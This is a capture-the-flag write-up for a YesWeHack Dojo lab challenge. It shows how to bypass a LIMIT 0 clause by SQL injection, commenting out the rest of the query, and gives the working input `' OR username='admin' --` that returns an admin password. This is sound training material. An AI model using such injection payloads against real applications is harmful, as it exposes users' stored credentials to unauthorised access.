# 💉 SQL Injection - Limiting the query

**🧭 Challenge URL:** https://dojo-yeswehack.com/challenge/play/d137a9ca-e061-40ed-b5b4-a6303ac837a8
**🧩 Category:** [Modules](https://dojo-yeswehack.com/learn/vulnerabilities/sqli)
**✍️ Author:** [YesWeHack](https://dojo-yeswehack.com/user/52828427-f066-4d31-af22-83b74ddd5867)

---

## 🧠 Skills

> **Required:** *Basic SQL syntax (`SELECT`, `WHERE`, `LIMIT`)*

> **Learned:** *Bypassing SQL clauses using inline comments (`--`), Targeting specific records with SQL injection (`OR username = 'admin'`)*

---

## 💬 Information

> **Limiting the query**
> This query should give us the any password, but the limit 0 prevent it.
> Can you bypass it ?
> **Goal: recover the admin password**

**Code**
```sql
SELECT password FROM users WHERE username = '' LIMIT 0;
```

---

## 📜 Write Up

In this challenge, we notice two things: first, there is no WAF filter; second, `LIMIT 0` prevents any results from being returned.

In SQL, setting `LIMIT` to `0` means no rows will ever be returned, so we need to neutralize this clause.

To do this, we can comment out the rest of the query using `--`, since nothing prevents us from doing so.

This gives us:
```sql
SELECT password FROM users WHERE username = ''-- LIMIT 0;
```

However, nothing is returned yet. Why? Because `username` is still compared to `''`, which does not help us. To fix this, we can add `OR username = 'admin'` so we can retrieve the admin password:

```sql
SELECT password FROM users WHERE username = '' OR username='admin' -- LIMIT 0;
```

- **Input:** `' OR username='admin' --`
- **Result:** `[{"password":"FLAG{w8e4xvml6wvritfiyydik}"}]`